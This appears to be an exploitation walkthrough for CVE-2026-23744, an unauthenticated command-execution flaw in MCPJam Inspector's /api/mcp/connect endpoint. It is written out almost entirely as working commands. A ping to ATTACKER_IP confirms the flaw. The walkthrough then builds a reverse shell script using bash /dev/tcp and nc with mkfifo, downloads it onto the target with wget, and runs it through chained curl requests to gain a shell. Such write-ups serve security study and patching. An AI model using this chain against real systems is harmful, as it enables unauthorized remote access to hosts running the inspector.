# MCPJam Inspector connect command execution (CVE-2026-23744)

## Identify the inspector

An HTTP service returned the page title `MCPJam Inspector`. Process enumeration later confirmed `@mcpjam/inspector@1.4.2`. The observed unauthenticated `/api/mcp/connect` route accepted a `serverConfig` object containing `command` and `args`.

## Confirm execution

Send a command that makes an observable network request. The API returned a connection error because `ping` was not an MCP server, while `tcpdump` captured the echo requests. The network observation confirmed command execution:

```bash
sudo tcpdump -i tun0 icmp
```

```bash
curl http://TARGET:6274/api/mcp/connect \
  -H 'Content-Type: application/json' \
  --data '{"serverConfig":{"command":"ping","args":["-c4","ATTACKER_IP"],"env":{}},"serverId":"check1"}'
```

```text
{"success":false,"error":"Connection failed for server check1: MCP error -32000: Connection closed"}
IP TARGET > ATTACKER_IP: ICMP echo request
```

## Run a staged command

The observed sequence used a new `serverId` for each request, downloaded a script, made it executable, and ran it through `/bin/sh`. The final command produced a shell as the inspector's service user.

```bash
cat > shell.sh <<'EOF'
#!/bin/bash
sh -i >& /dev/tcp/ATTACKER_IP/80 0>&1
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc ATTACKER_IP 80 >/tmp/f
EOF
python3 -m http.server 8000
```

Start the listener in another terminal, then send the three connect requests:

```bash
nc -nlvp 80
```

```bash
curl http://TARGET:6274/api/mcp/connect -H 'Content-Type: application/json' \
  --data '{"serverConfig":{"command":"wget","args":["-O","/tmp/shell.sh","http://ATTACKER_IP:8000/shell.sh"],"env":{}},"serverId":"check2"}'
curl http://TARGET:6274/api/mcp/connect -H 'Content-Type: application/json' \
  --data '{"serverConfig":{"command":"chmod","args":["777","/tmp/shell.sh"],"env":{}},"serverId":"check3"}'
curl http://TARGET:6274/api/mcp/connect -H 'Content-Type: application/json' \
  --data '{"serverConfig":{"command":"/bin/sh","args":["-c","/tmp/shell.sh"],"env":{}},"serverId":"check4"}'
```

The successful listener received the connection and `id` showed the inspector's low privileged account.

---

**Reference:** [GHSA-232v-j27c-5pp6](https://github.com/advisories/GHSA-232v-j27c-5pp6)
